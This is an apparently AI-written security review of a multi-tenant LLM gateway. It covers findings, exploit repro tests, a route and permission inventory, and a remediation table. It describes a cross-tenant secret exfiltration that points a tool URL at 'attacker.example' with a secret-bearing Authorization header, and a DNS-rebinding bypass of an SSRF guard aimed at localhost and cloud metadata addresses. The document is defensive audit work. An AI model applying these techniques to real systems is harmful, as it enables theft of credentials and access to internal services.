# LLM Gateway: independent security and correctness review (Opus)

Date: 2026-12-22. Scope: `apps/gateway` (read-only), including the earlier review's fixes and every feature added since. No source or test files were changed.

**Method.** I read the code and wrote targeted exploit tests in a scratch directory (`/private/tmp/claude-501/s/165245194877/scratchpad/review/`, files `test_*.py`). These tests used in-process ASGI against in-memory SQLite. No ports were opened, and there were no real provider or network calls (respx/monkeypatched DNS). Each finding below marked **Reproduced** was confirmed by a passing exploit test. The existing suite passes: 1049 tests.

---

## Findings

### HIGH-1: Tool Gateway lets one tenant steal secrets from the platform or another tenant through `TOOL_SECRET_*` header references. **Reproduced.**

- **Where:** `gateway/tools/service.py:91-97` (`validate_definition`) and `:304-309` (`_run_http`). `gateway/tools/ssrf.py` allows any public host when `allowed_hosts` and `TOOLS_ALLOWED_HOSTS` are empty.
- **Problem:** A `tenant_admin` holds `tools:manage`, so they can create an `http` tool with:
  - `config.url = https://attacker.example/...`
  - `headers: {"Authorization": {"env": "TOOL_SECRET_<ANY>", "prefix": "Bearer "}}`
  
  The only check is the env-name prefix. Nothing ties a `TOOL_SECRET_*` variable to a tenant or to a host. Invoking the tool sends the process-wide secret to the attacker's host. The same attack works with `PATCH /admin/tools/{name}`: re-point the URL of an existing tool that already carries a secret.
- **Repro:** `test_tools_exploit.py::test_tool_secret_exfil_cross_tenant`. The acme tenant_admin received `Authorization: Bearer super-secret-globex-token` at `attacker.example`.
- **Fix (do at least one):**
  - Make header secret references platform_admin-only.
  - Or namespace secrets per tenant (`TOOL_SECRET_<TENANT>_*`, checked against `rec.tenant_id`) and keep them in the per-tenant encrypted store (BYOK-style, AAD bound to tenant and tool).
  - When a tool carries a secret, require a non-empty platform-pinned `allowed_hosts` that the tenant cannot edit.
  - Re-validate the host binding on every PATCH of `config`.

### MEDIUM-1: A tenant admin can lift a legal hold, then erase data and shorten retention. **Reproduced.**

- **Where:** `gateway/routers/governance.py:78` (`put_pol`). `GovernancePolicy.legal_hold` is writable by anyone with `governance:manage`, and `tenant_admin` has it.
- **Repro:** `test_gov_exploit.py::test_tenant_admin_lifts_legal_hold`.
  1. Platform sets `legal_hold=true`.
  2. Acme tenant_admin's erasure returns 409.
  3. The same tenant_admin PUTs `legal_hold=false` and `audit_events: 30` (200).
  4. Erasure now succeeds (200).
- **Impact:** A hold exists precisely to stop the tenant from destroying evidence, so it should not be tenant-controlled. The same route also lets the tenant clear `allowed_regions` and `encrypt_logs`. That may be acceptable, but it should be a deliberate decision.
- **Fix:** Only platform_admin may change `legal_hold`, as with `locked` / `min_pii_mode`. Consider a platform "locked" flag for residency and encryption fields. Audit the transition explicitly.

### MEDIUM-2: The SSRF guard can be bypassed by DNS rebinding, because the check is not pinned to the connection. Partly reproduced.

- **Where:** `gateway/tools/ssrf.py:check_url` resolves the host and validates the IPs. Then `service.py:321` (`http.stream(url)`) and `analytics/alerts.py:158` (webhook `http.post`) resolve again inside httpx.
- **Exploit:** A low-TTL attacker domain answers a public IP to the check and `127.0.0.1` / `169.254.169.254` to the real connect.
- **Repro:** `test_dns_rebinding_toctou` shows the outbound request goes to the hostname rather than the vetted IP, so a second resolution happens. I did not run a live rebinding attack (no network allowed).
- **Fix:** Connect to the vetted IP. Use a custom httpx transport or `AsyncHTTPTransport` with a resolver that returns only the checked addresses, keeping the Host/SNI header. Alternatively, send egress through an egress proxy that enforces the policy.

### MEDIUM-3: `/v1/embeddings` ignores the kill switch and limits (pauses, quotas, spend caps, concurrency). **Reproduced.**

- **Where:** `gateway/providers/embeddings.py:324ff` (`_embed_inner`). It does RBAC, rate limits, ABAC and budgets, but never calls `LimitsEnforcer.enforce_pre` / `record_post`, and does not check provider pauses.
- **Repro:** `test_pause2.py`. After `POST /admin/limits/pause {kind: tenant}`, chat returns 503 but embeddings still returns 200.
- **Same gap elsewhere:** `/v1/tools/*/invoke` and `/mcp` also run under a tenant pause (`test_pause.py`: tool → 200). That may be intentional because tools spend no model tokens, but it should be documented.
- **Fix:** Call `enforce_pre` / `record_post` in the embeddings path, and apply `pause_check` to its candidates.

### MEDIUM-4: Batch jobs are visible and runnable by any application in the same tenant. **Reproduced.**

- **Where:** `gateway/routers/batch.py:199` (`_job_or_404` filters by tenant only). Also `run_job` at `:231` executes the stored requests under the runner's identity.
- **Repro:** `test_misc.py::test_batch_cross_app_same_tenant`. App `other-app` ran the job of `salesforce-crm` and read its results, including the prompt text "secret plan".
- **Impact:**
  - Data crosses between applications in the same tenant.
  - Cost is attributed to the wrong application.
  - The runner's policies apply instead of the creator's.
- **Fix:** Scope jobs to `(tenant_id, application_id)`, or to `created_by`, unless the caller is a manager. Run the items under the creator's application policy.

### MEDIUM-5: A developer can turn on tenant-wide prompt/response capture for eval samples. **Reproduced.**

- **Where:** `gateway/routers/evals.py:717` (`put_capture_policy` requires `evals:manage`). `developer` has `evals:manage` (`authz/permissions.py:21`).
- **Repro:** `test_misc.py::test_developer_enables_capture` returns 200.
- **Impact:** Once enabled (sample_rate up to 1.0, max_chars up to 4000), redacted prompts from every application in the tenant are stored and readable by `evals:read`, which includes `viewer`. This bypasses the platform's `LOG_PROMPTS=false` default.
- **Redaction does hold:** the E2E test found no raw PII in samples. The problem is a privacy opt-in held by too low a role.
- **Fix:** Require `governance:manage` or `tenant_admin` for the capture policy, or a separate `evals:capture` permission.

### LOW-1: The raw OpenAI `user` field is stored in request logs, which can be PII. **Reproduced.**

- **Where:** `gateway/core/pipeline.py:909`: `user_id=user[:128]`. It also appears in showback `group_by=user` (CSV/JSON) and in Anthropic `metadata.user_id`.
- **Repro:** `test_e2e_pii.py` sent `user: jane.doe@example.com`, and it appears verbatim in `/admin/logs` (`user_id`). Every other PII sink was clean (see the verified list).
- **Fix:** Store an HMAC of `user` (with a per-tenant key), or run it through `redact_text`. Erasure can keep matching on the HMAC.

### LOW-2: Non-ASCII cron or metrics tokens cause a 500.

- **Where:** `gateway/analytics/metrics.py:39` and `gateway/routers/alerts.py:102`. Both call `hmac.compare_digest(str, str)`, which raises `TypeError` on non-ASCII input. `governance._cron_ok` encodes first and is fine.
- **Repro:** `test_gov_exploit.py::test_cron_non_ascii` returns 500 on `/cron/alerts` and `/metrics`.
- **Impact:** No bypass, but it produces error-log noise and a 5xx.
- **Fix:** Compare `.encode()`d bytes.

### LOW-3: Tool approval four-eyes is enforced per credential, not per person.

- **Where:** `gateway/tools/service.py:245` compares `requested_by == identity.subject`, which is `apikey:<id>`.
- **Problem:** A tenant_admin can mint a second tenant_admin key (`grantable_roles` allows equal roles) and approve their own call. Code reading only; not reproduced.
- **Fix:** Compare `created_by` / human principal, or require that the approver is a JWT/OIDC user and not an API key.

### LOW-4: Streaming does not restore tool-call arguments in `redact_restore` mode.

- **Where:** `gateway/core/pipeline.py:754-758`. Streamed `tool_call_deltas` are passed through without `_restore_tool_calls`, while the non-stream path restores them.
- **Impact:** This is a correctness issue, not a leak: clients see placeholders like `[EMAIL_1]` in streamed tool args. Code reading only.

### LOW-5: Output placeholders collide with input placeholders in `redact` mode.

- **Where:** `pipeline._output_text_processing` seeds counters from `ctx.pii_mapping`, which is empty in `redact` mode.
- **Problem:** Output PII is numbered from 1 again, so `[EMAIL_1]` can name two different values in one response. Observed in `test_e2e_pii.py` output.
- **Impact:** No leak. It is ambiguous for clients and evals.

### LOW-6: Configuration hazards (code reading)

- **Login throttle trusts the first `X-Forwarded-For` entry on Vercel** (`routers/auth.py:26`). If Vercel passes a client-supplied XFF through, an attacker who rotates the value gets around both the per-IP and the IP+user buckets. Prefer `x-vercel-forwarded-for` / `x-real-ip`. Unverified against real Vercel behaviour.
- **`LIMITS_FAIL_OPEN` defaults to `true`** (`config.py:118`). If KV is down, the kill switch and spend caps are skipped. Consider failing closed for `global`/`tenant` pauses.
- **HA backups default to `tempfile.gettempdir()/gateway-backups`** (`routers/ha.py:34`), created with the default umask. On a shared host the archives (key hashes, BYOK ciphertext) are world-readable. Create the directory with 0700 and the files with 0600.

---

## Earlier fixes re-verified

**Reproduced / tested** means I ran an exploit test against it. **Code reading** means I only read the code.

| Earlier fix | Status | Evidence |
|---|---|---|
| Key rotation privilege escalation | OK (code reading) | `_require_may_manage` plus `grantable_roles` on rotate and revoke. platform_admin keys are bound to the `platform` tenant. |
| Client X-Request-ID | OK (tested) | The internal id is always server-generated. The client value is validated by regex and echoed as `X-Client-Request-ID` (`test_misc::test_client_request_id`). |
| Streaming PII with split/whitespace, including the coordinator's DOB hold-buffer and DOB regex fix | OK (tested) | Fuzzed `_StreamText` with random chunk sizes (1 to 40) and offsets 0/70/150/300 over email, spaced card, SSN, DOB (`DOB:`, `date of birth`, `Born on March 3, 1975`), phone, IBAN and AWS key. No raw value was emitted (`test_stream_pii.py`). A real SSE stream with the email split over 4 deltas was also clean (`test_e2e_pii.py`). |
| Stream deadline / attempt cap / provider pause | OK (code reading) | `router._candidates` checks the remaining deadline, `max_provider_attempts` and `pause_check`. `_maybe_retry` keeps one attempt in reserve for fallback. |
| Provider 401 fallback | OK (code reading) | `ProviderAuthError` can be skipped, records a breaker failure, and surfaces as a generic 502 without the upstream body. |
| Locked policies / `min_pii_mode` (including rollback and import) | OK (code reading) | `config_mgmt/core.apply_content` rejects changes to locked policies and limits, prevents non-platform lock, and keeps `min_pii_mode`. `bundle.plan_import` marks locked items as conflicts. `PolicyRepo.update` is tenant-scoped, so import or rollback cannot overwrite another tenant's policy id. |
| Login throttle | OK, with LOW-6 caveat | Per (IP+user) and per-IP buckets. |
| OIDC hardening | OK (code reading) | RS256/ES256 only. `iss`, `aud`, `exp` and `sub` required. Rate-limited JWKS re-fetch, negative kid cache, and a platform_admin role from the IdP is excluded by default. |
| Body-size limits | OK (tested) | Chunked bodies over the cap return 413 on chat, `/v1/messages`, `/mcp` and embeddings. |
| Scoped budgets | Not re-verified in depth | Only checked that `budgets.check` / `record` are called with `_budget_aliases` on every chat path. |

## New features: verified OK

| Area | Result |
|---|---|
| Cross-tenant authorization sweep | All 172 `/admin`, `/v1`, `/mcp` and `/metrics` method/path pairs were called as anonymous, app, viewer, developer, and a globex tenant_admin targeting `tenant_id=acme` (`test_authz_sweep.py`, `sweep.txt`). Anonymous never got through. No globex call returned acme data. The only 200s were global or own-tenant resources (models, routes, regions, own tools/RAG, own alerts evaluate). |
| PII end to end | Tested chat (stream and non-stream) and `/v1/messages`, with PII in system, user and Anthropic `tool_result`, `LOG_PROMPTS=true`, and capture at 100%. The provider never saw raw PII. Responses, log previews, audit, KV/cache and eval samples were clean. The one exception is the `user` field (LOW-1). |
| Tool approvals | Cross-tenant approve returns 404. The token is bound to tool, args hash, requester and TTL, and can be used once. |
| `/mcp` | Tool-level `tools:read` / `tools:invoke` are checked per method. A viewer's `tools/call` is denied. |
| Anthropic `/v1/messages` | Authentication and `chat:invoke` are enforced manually, and it uses the same `ChatPipeline`. |
| RAG | Every route is tenant-scoped by identity. Documents are redacted at ingest and again at retrieval. Chunks that look like prompt injection are dropped. Titles are neutralized. |
| Analytics | `group_by` is validated against an allow-list in Python, so there is no SQL injection. CSV cells starting with `= + - @ \t \r` are neutralized. |
| Metrics | Requires `METRICS_TOKEN` or platform_admin. Labels have no tenant, user or key dimensions, and `error_code` is capped at 40 values. |
| HA | All routes are platform-only. Download names must match a strict regex. Restore reads only known table names from the archive, and the restore test uses a temporary SQLite database. |
| Secrets | Platform-only. Values are never returned (masked reference plus error code). `file:` references are restricted to allowed directories. |
| BYOK / crypto | AES-256-GCM with HKDF and AAD `byok:{tenant}:{provider}`. Write-only responses (last4). The dev master key is used only in dev environments outside Vercel, and the Dockerfile and compose default to `production`. |
| Cron | `/cron/purge` and `/cron/alerts` require `CRON_SECRET` and are disabled without it. |

**Not reviewed in depth:**
- Bedrock SigV4 signer correctness.
- Azure adapter beyond `valid_resource`.
- Scheduled overlay activation timing.
- Config simulate.
- Response validation repair-prompt content.
- Scoped-budget arithmetic.

---

## Route / permission inventory

`AUTH` means `get_current_identity` is required. A permission listed is enforced by `require()`. Routes with no listed dependency do their own checks:

- `/v1/messages*`: manual authentication plus `chat:invoke`.
- `/mcp`: per-method `tools:read` / `tools:invoke`.
- `/metrics`: `METRICS_TOKEN` or platform_admin.
- `/cron/*`: `CRON_SECRET`.

Tenant scoping:
- `/v1/*` uses the identity's tenant.
- `/admin/*` uses `resolve_tenant`: another tenant returns 403, and other-tenant ids return 404.
- Platform-only permissions are `tenants:manage`, `models:manage`, `providers:read` and `secrets:manage`. The `/admin/ha/*` routes use `tenants:manage`.

| Method | Path | Requires [module] |
|---|---|---|
| GET | `/health` |   [health] |
| GET | `/ready` |   [health] |
| GET | `/version` |   [health] |
| POST | `/auth/token` |   [auth] |
| GET | `/auth/me` |   AUTH [auth] |
| POST | `/v1/chat/completions` |   chat:invoke AUTH [openai_compat] |
| GET | `/v1/models` |   models:read AUTH [openai_compat] |
| POST | `/v1/gateway/chat` |   chat:invoke AUTH [simple_chat] |
| POST | `/chat` |   chat:invoke AUTH [simple_chat] |
| GET | `/admin/tenants` |   tenants:manage AUTH [admin_tenants] |
| POST | `/admin/tenants` |   tenants:manage AUTH [admin_tenants] |
| GET | `/admin/tenants/{tenant_id}` |   applications:manage AUTH [admin_tenants] |
| PATCH | `/admin/tenants/{tenant_id}` |   tenants:manage AUTH [admin_tenants] |
| GET | `/admin/tenants/{tenant_id}/applications` |   applications:manage AUTH [admin_tenants] |
| POST | `/admin/tenants/{tenant_id}/applications` |   applications:manage AUTH [admin_tenants] |
| PATCH | `/admin/applications/{application_id}` |   applications:manage AUTH [admin_tenants] |
| POST | `/admin/api-keys` |   keys:manage AUTH [admin_keys] |
| GET | `/admin/api-keys` |   keys:manage AUTH [admin_keys] |
| POST | `/admin/api-keys/{key_id}/rotate` |   keys:manage AUTH [admin_keys] |
| DELETE | `/admin/api-keys/{key_id}` |   keys:manage AUTH [admin_keys] |
| GET | `/admin/api-keys/{key_id}/usage` |   keys:manage AUTH [admin_keys] |
| GET | `/admin/models` |   models:read AUTH [admin_models] |
| POST | `/admin/models` |   models:manage AUTH [admin_models] |
| PUT | `/admin/models/{alias}` |   models:manage AUTH [admin_models] |
| DELETE | `/admin/models/{alias}` |   models:manage AUTH [admin_models] |
| GET | `/admin/routes` |   models:read AUTH [admin_models] |
| GET | `/admin/routes/{alias}` |   models:read AUTH [admin_models] |
| PUT | `/admin/routes/{alias}` |   models:manage AUTH [admin_models] |
| DELETE | `/admin/routes/{alias}` |   models:manage AUTH [admin_models] |
| GET | `/admin/providers` |   providers:read AUTH [admin_models] |
| GET | `/admin/policies/effective` |   policies:manage AUTH [admin_policies] |
| GET | `/admin/policies` |   policies:manage AUTH [admin_policies] |
| POST | `/admin/policies` |   policies:manage AUTH [admin_policies] |
| PUT | `/admin/policies/{policy_id}` |   policies:manage AUTH [admin_policies] |
| DELETE | `/admin/policies/{policy_id}` |   policies:manage AUTH [admin_policies] |
| GET | `/admin/tenants/{tenant_id}/guardrails` |   guardrails:manage AUTH [admin_policies] |
| PUT | `/admin/tenants/{tenant_id}/guardrails` |   guardrails:manage AUTH [admin_policies] |
| POST | `/admin/guardrails/test` |   guardrails:manage AUTH [admin_policies] |
| GET | `/admin/prompt-templates` |   templates:manage AUTH [admin_policies] |
| POST | `/admin/prompt-templates` |   templates:manage AUTH [admin_policies] |
| GET | `/admin/prompt-templates/{name}` |   templates:manage AUTH [admin_policies] |
| GET | `/admin/logs` |   logs:read AUTH [admin_observability] |
| GET | `/admin/logs/{request_id}` |   logs:read AUTH [admin_observability] |
| GET | `/admin/usage/summary` |   usage:read AUTH [admin_observability] |
| GET | `/admin/audit` |   audit:read AUTH [admin_observability] |
| POST | `/v1/messages` |   [anthropic_compat] |
| POST | `/v1/messages/count_tokens` |   [anthropic_compat] |
| POST | `/v1/embeddings` |   chat:invoke AUTH [embeddings] |
| POST | `/v1/batch/chat` |   chat:invoke AUTH [batch] |
| POST | `/v1/batch/jobs` |   chat:invoke AUTH [batch] |
| POST | `/v1/batch/jobs/{job_id}/run` |   chat:invoke AUTH [batch] |
| GET | `/v1/batch/jobs/{job_id}` |   chat:invoke AUTH [batch] |
| POST | `/v1/rag/collections` |   rag:manage AUTH [rag] |
| GET | `/v1/rag/collections` |   rag:read AUTH [rag] |
| DELETE | `/v1/rag/collections/{collection_id}` |   rag:manage AUTH [rag] |
| POST | `/v1/rag/collections/{collection_id}/documents` |   rag:manage AUTH [rag] |
| GET | `/v1/rag/collections/{collection_id}/documents` |   rag:read AUTH [rag] |
| DELETE | `/v1/rag/collections/{collection_id}/documents/{doc_id}` |   rag:manage AUTH [rag] |
| POST | `/v1/rag/search` |   rag:read AUTH [rag] |
| GET | `/v1/tools` |   tools:read AUTH [tools] |
| GET | `/v1/tools/{name}` |   tools:read AUTH [tools] |
| POST | `/v1/tools/{name}/invoke` |   tools:invoke AUTH [tools] |
| POST | `/v1/tools/execute-batch` |   tools:invoke AUTH [tools] |
| POST | `/v1/tools/approvals/{approval_id}/approve` |   tools:approve AUTH [tools] |
| POST | `/v1/tools/approvals/{approval_id}/deny` |   tools:approve AUTH [tools] |
| POST | `/mcp` |   AUTH [tools] |
| GET | `/admin/tools/approvals` |   tools:manage AUTH [tools] |
| GET | `/admin/tools/invocations` |   tools:manage AUTH [tools] |
| GET | `/admin/tools` |   tools:manage AUTH [tools] |
| POST | `/admin/tools` |   tools:manage AUTH [tools] |
| GET | `/admin/tools/{name}` |   tools:manage AUTH [tools] |
| PATCH | `/admin/tools/{name}` |   tools:manage AUTH [tools] |
| POST | `/admin/tools/{name}/enable` |   tools:manage AUTH [tools] |
| POST | `/admin/tools/{name}/disable` |   tools:manage AUTH [tools] |
| PUT | `/admin/tools/{name}/allow-list` |   tools:manage AUTH [tools] |
| DELETE | `/admin/tools/{name}` |   tools:manage AUTH [tools] |
| GET | `/admin/limits/policies` |   limits:read AUTH [limits] |
| POST | `/admin/limits/policies` |   limits:manage AUTH [limits] |
| GET | `/admin/limits/policies/{policy_id}` |   limits:read AUTH [limits] |
| PUT | `/admin/limits/policies/{policy_id}` |   limits:manage AUTH [limits] |
| DELETE | `/admin/limits/policies/{policy_id}` |   limits:manage AUTH [limits] |
| GET | `/admin/limits/effective` |   limits:read AUTH [limits] |
| GET | `/admin/limits/usage` |   limits:read AUTH [limits] |
| GET | `/admin/limits/pauses` |   limits:read AUTH [limits] |
| POST | `/admin/limits/pause` |   limits:manage AUTH [limits] |
| POST | `/admin/limits/resume` |   limits:manage AUTH [limits] |
| GET | `/v1/runs/{run_id}` |   chat:invoke AUTH [limits] |
| GET | `/admin/limits/runs/tripped` |   limits:read AUTH [limits] |
| POST | `/admin/limits/runs/{run_id}/reset` |   limits:manage AUTH [limits] |
| GET | `/admin/limits/consumers/tripped` |   limits:read AUTH [limits] |
| POST | `/admin/limits/consumers/reset` |   limits:manage AUTH [limits] |
| GET | `/admin/limits/status` |   limits:read AUTH [limits] |
| POST | `/v1/feedback` |   chat:invoke AUTH [evals] |
| POST | `/admin/evals/datasets` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/datasets` |   evals:read AUTH [evals] |
| GET | `/admin/evals/datasets/{dataset_id}` |   evals:read AUTH [evals] |
| PUT | `/admin/evals/datasets/{dataset_id}` |   evals:manage AUTH [evals] |
| DELETE | `/admin/evals/datasets/{dataset_id}` |   evals:manage AUTH [evals] |
| POST | `/admin/evals/datasets/{dataset_id}/import` |   evals:manage AUTH [evals] |
| POST | `/admin/evals/evals` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/evals` |   evals:read AUTH [evals] |
| GET | `/admin/evals/evals/{eval_id}` |   evals:read AUTH [evals] |
| PUT | `/admin/evals/evals/{eval_id}` |   evals:manage AUTH [evals] |
| DELETE | `/admin/evals/evals/{eval_id}` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/evals/{eval_id}/trend` |   evals:read AUTH [evals] |
| POST | `/admin/evals/runs` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/runs` |   evals:read AUTH [evals] |
| GET | `/admin/evals/runs/{run_id}` |   evals:read AUTH [evals] |
| DELETE | `/admin/evals/runs/{run_id}` |   evals:manage AUTH [evals] |
| POST | `/admin/evals/runs/{run_id}/continue` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/runs/{run_id}/results` |   evals:read AUTH [evals] |
| GET | `/admin/evals/runs/{run_id}/compare` |   evals:read AUTH [evals] |
| GET | `/admin/evals/runs/{run_id}/export` |   evals:read AUTH [evals] |
| POST | `/admin/evals/gate` |   evals:read AUTH [evals] |
| POST | `/admin/evals/online/run` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/online/summary` |   evals:read AUTH [evals] |
| GET | `/admin/evals/feedback` |   evals:read AUTH [evals] |
| GET | `/admin/evals/logs/{request_id}` |   evals:read AUTH [evals] |
| POST | `/admin/evals/samples` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/samples` |   evals:read AUTH [evals] |
| POST | `/admin/evals/samples/judge` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/capture-policy` |   evals:read AUTH [evals] |
| PUT | `/admin/evals/capture-policy` |   evals:manage AUTH [evals] |
| DELETE | `/admin/evals/samples/{sample_id}` |   evals:manage AUTH [evals] |
| GET | `/admin/evals/overview` |   evals:read AUTH [evals] |
| GET | `/admin/governance/policy` |   governance:manage AUTH [governance] |
| PUT | `/admin/governance/policy` |   governance:manage AUTH [governance] |
| POST | `/admin/governance/purge` |   governance:manage AUTH [governance] |
| GET,POST | `/cron/purge` |   [governance] |
| POST | `/admin/governance/erasure` |   governance:manage AUTH [governance] |
| GET | `/admin/governance/export` |   governance:manage AUTH [governance] |
| POST | `/admin/governance/offboard` |   governance:manage AUTH [governance] |
| GET | `/admin/governance/regions` |   governance:manage AUTH [governance] |
| GET | `/admin/governance/logs/{request_id}` |   governance:manage AUTH [governance] |
| GET | `/admin/secrets/references` |   secrets:manage AUTH [secrets] |
| POST | `/admin/secrets/test-resolve` |   secrets:manage AUTH [secrets] |
| POST | `/admin/secrets/rotate` |   secrets:manage AUTH [secrets] |
| GET | `/admin/byok/keys` |   byok:manage AUTH [byok] |
| GET | `/admin/byok/keys/{provider}` |   byok:manage AUTH [byok] |
| PUT | `/admin/byok/keys/{provider}` |   byok:manage AUTH [byok] |
| PATCH | `/admin/byok/keys/{provider}` |   byok:manage AUTH [byok] |
| DELETE | `/admin/byok/keys/{provider}` |   byok:manage AUTH [byok] |
| POST | `/admin/byok/rotate-master` |   byok:manage AUTH [byok] |
| GET | `/admin/config/versions` |   config:read AUTH [config_mgmt] |
| GET | `/admin/config/versions/{version_id}` |   config:read AUTH [config_mgmt] |
| GET | `/admin/config/diff` |   config:read AUTH [config_mgmt] |
| POST | `/admin/config/rollback` |   config:manage AUTH [config_mgmt] |
| GET | `/admin/config/export` |   config:read AUTH [config_mgmt] |
| POST | `/admin/config/import` |   config:manage AUTH [config_mgmt] |
| POST | `/admin/config/simulate` |   config:draft AUTH [config_mgmt] |
| POST | `/admin/config/drafts` |   config:draft AUTH [config_mgmt] |
| GET | `/admin/config/drafts` |   config:read AUTH [config_mgmt] |
| GET | `/admin/config/drafts/{draft_id}` |   config:read AUTH [config_mgmt] |
| POST | `/admin/config/drafts/{draft_id}/publish` |   config:publish AUTH [config_mgmt] |
| POST | `/admin/config/drafts/{draft_id}/promote` |   config:publish AUTH [config_mgmt] |
| POST | `/admin/config/drafts/{draft_id}/abort` |   config:publish AUTH [config_mgmt] |
| DELETE | `/admin/config/drafts/{draft_id}` |   config:draft AUTH [config_mgmt] |
| POST | `/admin/billing/reconciliations` |   providers:read AUTH [analytics] |
| GET | `/admin/billing/reconciliations` |   providers:read AUTH [analytics] |
| GET | `/admin/billing/reconciliations/{run_id}` |   providers:read AUTH [analytics] |
| GET | `/admin/billing/showback` |   usage:read AUTH [analytics] |
| GET | `/admin/billing/showback/export` |   usage:read AUTH [analytics] |
| GET | `/admin/billing/cost-tags` |   usage:read AUTH [analytics] |
| PUT | `/admin/billing/cost-tags` |   applications:manage AUTH [analytics] |
| DELETE | `/admin/billing/cost-tags/{application_id}` |   applications:manage AUTH [analytics] |
| GET | `/admin/billing/trends` |   usage:read AUTH [analytics] |
| GET | `/metrics` |   [metrics] |
| GET | `/admin/alerts/rules` |   limits:read AUTH [alerts] |
| POST | `/admin/alerts/rules` |   limits:manage AUTH [alerts] |
| GET | `/admin/alerts/rules/{rule_id}` |   limits:read AUTH [alerts] |
| PUT | `/admin/alerts/rules/{rule_id}` |   limits:manage AUTH [alerts] |
| DELETE | `/admin/alerts/rules/{rule_id}` |   limits:manage AUTH [alerts] |
| GET | `/admin/alerts/history` |   limits:read AUTH [alerts] |
| POST | `/admin/alerts/evaluate` |   limits:manage AUTH [alerts] |
| GET,POST | `/cron/alerts` |   [alerts] |
| GET | `/admin/ha/status` |   tenants:manage AUTH [ha] |
| POST | `/admin/ha/backup` |   tenants:manage AUTH [ha] |
| GET | `/admin/ha/backups` |   tenants:manage AUTH [ha] |
| GET | `/admin/ha/backups/{name}/download` |   tenants:manage AUTH [ha] |
| POST | `/admin/ha/verify` |   tenants:manage AUTH [ha] |


---

## Remediation

Status of each finding after the fixes. Tests live in `apps/gateway/tests/security/test_opus_review_regressions.py` unless noted. They were written from the exploit scripts in the review scratch directory. Every one asserts the opposite of the exploit's outcome. The H1 test is the converse of `test_tool_secret_exfil_cross_tenant`. The M1, M3, M4 and M5 tests are the converse of the corresponding exploit tests.

| Finding | Status | Test(s) | What changed |
|---|---|---|---|
| H1 tool secret exfiltration | **Fixed** | `test_h1_tenant_admin_cannot_attach_secret_header`, `test_h1_platform_secret_tools_need_tenant_namespace_and_pinned_hosts`, `test_h1_tenant_admin_cannot_repoint_secret_tool` | Tools with header secret references can only be created or have their `config` changed by platform_admin (403 otherwise, including PATCH). Env names must use the tenant namespace `TOOL_SECRET_<TENANT>_*`. A secret-bearing tool must pin `allowed_hosts` (no empty list, no `*`). The same check runs again at invoke time. Existing test `test_http_tool_success_with_secret_and_literal_secret_rejected` was updated to this model. |
| M1 legal hold / retention | **Fixed** | `test_m1_tenant_admin_cannot_lift_legal_hold_or_shorten_audit` | Only platform_admin can change `legal_hold`. While a hold is active the tenant cannot change the policy at all. A tenant cannot set audit retention below `max(GOVERNANCE_AUDIT_FLOOR_DAYS, current value)`. Hold changes are audited (`governance.legal_hold`). `allowed_regions` and `encrypt_logs` remain tenant-controlled (a deliberate choice, not changed). |
| M2 DNS rebinding | **Fixed** | `test_m2_pinned_backend_rejects_private_resolution`, `test_m2_pinned_backend_connects_to_validated_ip`, `test_m2_pinned_client_blocks_rebinding_end_to_end`, `test_m2_app_owned_egress_client_is_pinned` | New `PinnedPublicBackend` (httpcore network backend) resolves, validates that every address is public, and connects to that IP. Host header and TLS SNI/verification keep the original hostname. Used for tool calls and alert webhooks via `app.state.egress_http`. When the app is given an injected `http` client (all tests, MockTransport and respx), that client is used unchanged. Proxies and env trust are disabled on the egress client. Not run against a live rebinding DNS server. |
| M3 limits for embeddings / tools / `/mcp` | **Fixed** | `test_m3_embeddings_tools_mcp_honor_tenant_pause`, `test_m3_embeddings_call_quota` | Embeddings, tool invocations (including `/v1/tools/execute-batch` and `/mcp tools/call`) now go through `LimitsEnforcer.enforce_pre` and `record_post` with a lightweight context. Pauses (including model and provider pauses for embeddings), consumer breaker, call quotas, spend caps and concurrency apply. The chat-only per-request caps, run gate and loop guard are skipped. `/mcp` now surfaces limit errors as HTTP errors (503/429) rather than a 200 `isError`. |
| M4 batch cross-app | **Fixed** | `test_m4_batch_jobs_scoped_to_application` | Jobs are scoped to the creating application. Other applications in the tenant get 404 (read and run). tenant_admin and platform_admin may still manage all jobs. |
| M5 capture policy | **Fixed** | `test_m5_capture_policy_needs_tenant_admin_and_samples_need_manage` | `PUT /admin/evals/capture-policy` needs `governance:manage` (tenant_admin). Listing samples, and the `sample` field of `/admin/evals/logs/{id}`, need `evals:manage`; viewers no longer see them. RBAC matrix unchanged. |
| L1 raw `user` in logs | **Fixed** | `test_l1_user_field_is_hashed_and_erasure_still_matches`; `tests/integration/test_governance.py` updated | Request logs (chat and embeddings) store `u_<HMAC-SHA256(pepper, tenant, user)>`. Showback `group_by=user` therefore shows the hash. Erasure hashes the supplied `user_id` the same way and still matches legacy raw rows. Caveat: changing `API_KEY_PEPPER` breaks matching for rows written before the change. Batch job item bodies still hold the raw `user` until erased. |
| L2 non-ASCII token 500 | **Fixed** | `test_l2_non_ascii_tokens_are_rejected_not_500` | `hmac.compare_digest` on encoded bytes in `/metrics` and `/cron/alerts`. |
| L3 approval four-eyes | **Fixed** | `test_l3_approver_cannot_be_a_key_minted_by_the_requester` | The approver may not share a subject with the requester, and may not be in the requester's key-minting chain (up to 5 levels) or vice versa. Two unrelated keys minted by the same admin can still approve each other's calls. |
| L4 streaming tool-arg restore | **Fixed** | `test_l4_streamed_tool_args_restore_split_placeholders` | Streamed tool-call argument fragments are restored in `redact_restore` mode. A partial placeholder at a fragment boundary is held back and joined with the next fragment. Unit-tested only; no end-to-end streaming provider test. |
| L5 placeholder numbering | **Fixed** | `test_l5_output_placeholders_continue_after_input_numbering` | Output redaction continues numbering after the highest input placeholder in every PII mode (`ctx.pii_seed`). |
| L6a `X-Forwarded-For` | **Fixed** | `test_l6_xff_only_trusted_with_hops`, `test_l6_vercel_defaults_to_one_hop` | New `TRUSTED_PROXY_HOPS`. XFF is used only if it is above 0, taking the Nth entry from the right. The default is 1 on Vercel and 0 elsewhere. Not verified against real Vercel behaviour. |
